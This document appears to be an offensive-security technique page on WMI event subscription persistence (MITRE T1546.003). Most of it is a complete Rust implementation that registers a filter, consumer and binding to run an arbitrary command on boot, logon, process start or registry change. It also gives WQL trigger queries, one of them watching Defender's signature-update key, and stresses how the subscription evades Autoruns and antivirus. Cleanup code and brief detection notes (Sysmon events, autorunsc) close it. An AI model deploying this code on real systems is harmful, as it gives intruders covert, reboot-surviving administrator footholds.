# WMI Event Subscription Persistence (Rust)

## Overview

WMI (Windows Management Instrumentation) event subscriptions create persistent triggers by registering three WMI objects in the `ROOT\subscription` namespace:

1. **`__EventFilter`** — defines the WQL query that fires the event
2. **`CommandLineEventConsumer`** — defines the command to execute when the event fires
3. **`__FilterToConsumerBinding`** — links the filter to the consumer

- **MITRE ATT&CK**: T1546.003
- **Language**: Rust (`windows` crate, WMI COM interface)
- **Privilege**: Administrator (`ROOT\subscription` requires admin)
- **Persistence**: Survives reboots; stored in WMI repository (`%SystemRoot%\System32\wbem\Repository`)
- **Stealth**: High — WMI subscriptions are not shown by Autoruns by default; harder to detect

## Trigger Types

| Trigger | WQL Class | Namespace | Description |
|---------|-----------|-----------|-------------|
| `startup` | `Win32_LogonSession` (type=0) | `root\cimv2` | System boot (LogonType 0 = SYSTEM) |
| `logon` | `Win32_LogonSession` (type=2/3/7/10/11) | `root\cimv2` | User logon |
| `process` | `Win32_ProcessStartTrace` | `root\cimv2` | Specific process starts |
| `pcount` | `Win32_PerfFormattedData_PerfOS_System` | `root\cimv2` | Process count threshold |
| `tcount` | `Win32_PerfFormattedData_PerfOS_System` | `root\cimv2` | Thread count threshold |
| `registry` | `RegistryValueChangeEvent` / `RegistryKeyChangeEvent` | `root\default` | Registry key/value change |

## WQL Query Examples

```wql
-- Startup (LogonType 0 = System)
SELECT * FROM __InstanceCreationEvent WITHIN 5 
WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 0

-- Any user logon
SELECT * FROM __InstanceCreationEvent WITHIN 5 
WHERE TargetInstance ISA 'Win32_LogonSession' 
AND (TargetInstance.LogonType = 2 OR TargetInstance.LogonType = 7)

-- Process start
SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'notepad.exe'

-- Process count >= 250
SELECT * FROM __InstanceModificationEvent WITHIN 10 
WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' 
AND TargetInstance.Processes >= 250

-- Registry value change (Defender's SignatureUpdate key)
SELECT * FROM RegistryValueChangeEvent 
WHERE Hive = 'HKEY_LOCAL_MACHINE' 
AND KeyPath = 'SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates' 
AND ValueName = 'SignatureUpdateLastAttempted'
```

## Complete Rust Implementation

```rust
use windows::core::{BSTR, Result};
use windows::Win32::System::Com::{
    CLSCTX_INPROC_SERVER, COINIT_MULTITHREADED, CoCreateInstance, CoInitializeEx,
    CoInitializeSecurity, CoSetProxyBlanket, CoUninitialize, EOAC_NONE,
    RPC_C_AUTHN_LEVEL_CALL, RPC_C_AUTHN_LEVEL_DEFAULT, RPC_C_IMP_LEVEL_IMPERSONATE,
};
use windows::Win32::System::Rpc::{RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE};
use windows::Win32::System::Wmi::{
    IWbemClassObject, IWbemLocator, IWbemServices, WBEM_FLAG_CREATE_OR_UPDATE,
    WBEM_GENERIC_FLAG_TYPE, WbemLocator,
};

fn connect_to_wmi_subscription() -> Result<IWbemServices> {
    unsafe {
        let _ = CoInitializeEx(None, COINIT_MULTITHREADED).ok();
        let _ = CoInitializeSecurity(None, -1, None, None,
            RPC_C_AUTHN_LEVEL_DEFAULT, RPC_C_IMP_LEVEL_IMPERSONATE,
            None, EOAC_NONE, None);

        let locator: IWbemLocator = CoCreateInstance(&WbemLocator, None, CLSCTX_INPROC_SERVER)?;
        let empty = BSTR::new();

        let svc = locator.ConnectServer(
            &BSTR::from("ROOT\\subscription"),
            &empty, &empty, &empty, 0, &empty, None,
        )?;

        CoSetProxyBlanket(&svc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, None,
            RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, None, EOAC_NONE)?;

        Ok(svc)
    }
}

unsafe fn set_prop_str(obj: &IWbemClassObject, prop: &str, val: &str) -> Result<()> {
    use std::mem::ManuallyDrop;
    use windows::Win32::System::Variant::{VARIANT, VARIANT_0, VARIANT_0_0, VARIANT_0_0_0, VT_BSTR};
    let var = VARIANT {
        Anonymous: VARIANT_0 {
            Anonymous: ManuallyDrop::new(VARIANT_0_0 {
                vt: VT_BSTR,
                wReserved1: 0, wReserved2: 0, wReserved3: 0,
                Anonymous: VARIANT_0_0_0 {
                    bstrVal: ManuallyDrop::new(BSTR::from(val)),
                },
            }),
        },
    };
    obj.Put(&BSTR::from(prop), 0, &var, 0)
}

fn create_wmi_persistence(
    svc: &IWbemServices,
    filter_name: &str,   // Unique prefix for WMI objects
    wql_query: &str,
    event_namespace: &str, // "root\\cimv2" or "root\\default"
    command_line: &str,  // Full command to execute
) -> Result<()> {
    unsafe {
        // Step 1: Create __EventFilter
        let mut filter_class: Option<IWbemClassObject> = None;
        svc.GetObject(&BSTR::from("__EventFilter"), WBEM_GENERIC_FLAG_TYPE(0),
            None, Some(&mut filter_class), None)?;
        let filter_cls = filter_class.unwrap();
        let filter_inst = filter_cls.SpawnInstance(0)?;
        set_prop_str(&filter_inst, "Name", filter_name)?;
        set_prop_str(&filter_inst, "QueryLanguage", "WQL")?;
        set_prop_str(&filter_inst, "Query", wql_query)?;
        set_prop_str(&filter_inst, "EventNamespace", event_namespace)?;
        svc.PutInstance(&filter_inst,
            WBEM_GENERIC_FLAG_TYPE(WBEM_FLAG_CREATE_OR_UPDATE.0), None, None)?;
        println!("[+] EventFilter created: {}", filter_name);

        // Step 2: Create CommandLineEventConsumer
        let consumer_name = format!("{}_Consumer", filter_name);
        let mut consumer_class: Option<IWbemClassObject> = None;
        svc.GetObject(&BSTR::from("CommandLineEventConsumer"), WBEM_GENERIC_FLAG_TYPE(0),
            None, Some(&mut consumer_class), None)?;
        let consumer_cls = consumer_class.unwrap();
        let consumer_inst = consumer_cls.SpawnInstance(0)?;
        set_prop_str(&consumer_inst, "Name", &consumer_name)?;
        set_prop_str(&consumer_inst, "CommandLineTemplate", command_line)?;
        // set RunInteractively = false (bool variant, omitted for brevity, defaults to false)
        svc.PutInstance(&consumer_inst,
            WBEM_GENERIC_FLAG_TYPE(WBEM_FLAG_CREATE_OR_UPDATE.0), None, None)?;
        println!("[+] Consumer created: {}", consumer_name);

        // Step 3: Create __FilterToConsumerBinding
        let filter_path  = format!("__EventFilter.Name=\"{}\"", filter_name);
        let consumer_path = format!("CommandLineEventConsumer.Name=\"{}\"", consumer_name);
        let mut binding_class: Option<IWbemClassObject> = None;
        svc.GetObject(&BSTR::from("__FilterToConsumerBinding"), WBEM_GENERIC_FLAG_TYPE(0),
            None, Some(&mut binding_class), None)?;
        let binding_cls = binding_class.unwrap();
        let binding_inst = binding_cls.SpawnInstance(0)?;
        set_prop_str(&binding_inst, "Filter", &filter_path)?;
        set_prop_str(&binding_inst, "Consumer", &consumer_path)?;
        svc.PutInstance(&binding_inst,
            WBEM_GENERIC_FLAG_TYPE(WBEM_FLAG_CREATE_OR_UPDATE.0), None, None)?;
        println!("[+] Binding created");

        println!("[+] WMI subscription complete");
        println!("[i] Query: {}", wql_query);
        println!("[i] Command: {}", command_line);
        Ok(())
    }
}
```

## Cargo.toml Dependencies

```toml
[dependencies.windows]
version = "0.58"
features = [
    "Win32_System_Com",
    "Win32_System_Variant",
    "Win32_System_Wmi",
    "Win32_System_Rpc",
    "Win32_Foundation",
]
```

## Cleanup / Removal

```rust
fn remove_wmi_subscription(svc: &IWbemServices, name: &str) -> Result<()> {
    unsafe {
        let filter_path = format!("__EventFilter.Name=\"{}\"", name);
        let consumer_path = format!("CommandLineEventConsumer.Name=\"{}_Consumer\"", name);
        let binding_path = format!(
            "__FilterToConsumerBinding.Consumer=\"CommandLineEventConsumer.Name=\\\"{}_Consumer\\\"\",Filter=\"__EventFilter.Name=\\\"{}\\\"\"",
            name, name
        );
        let _ = svc.DeleteInstance(&BSTR::from(binding_path), WBEM_GENERIC_FLAG_TYPE(0), None, None);
        let _ = svc.DeleteInstance(&BSTR::from(consumer_path), WBEM_GENERIC_FLAG_TYPE(0), None, None);
        let _ = svc.DeleteInstance(&BSTR::from(filter_path), WBEM_GENERIC_FLAG_TYPE(0), None, None);
        println!("[+] WMI subscription removed: {}", name);
        Ok(())
    }
}
```

```powershell
# PowerShell cleanup
$name = "MyFilter"
Get-WMIObject -Namespace "root\subscription" -Class __FilterToConsumerBinding |
    Where-Object { $_.Filter -like "*$name*" } | Remove-WmiObject
Get-WMIObject -Namespace "root\subscription" -Class CommandLineEventConsumer |
    Where-Object { $_.Name -eq "${name}_Consumer" } | Remove-WmiObject
Get-WMIObject -Namespace "root\subscription" -Class __EventFilter |
    Where-Object { $_.Name -eq $name } | Remove-WmiObject
```

## Detection Notes

- WMI subscriptions persist in `%SystemRoot%\System32\wbem\Repository`
- PowerShell: `Get-WMIObject -Namespace root\subscription -Class __EventFilter`
- Sysmon Event ID 19/20/21: WMI filter/consumer/binding activity
- Autoruns `/wmi` switch: `autorunsc.exe -a w`
- High stealth: subscriptions survive AV scans, disk forensics harder
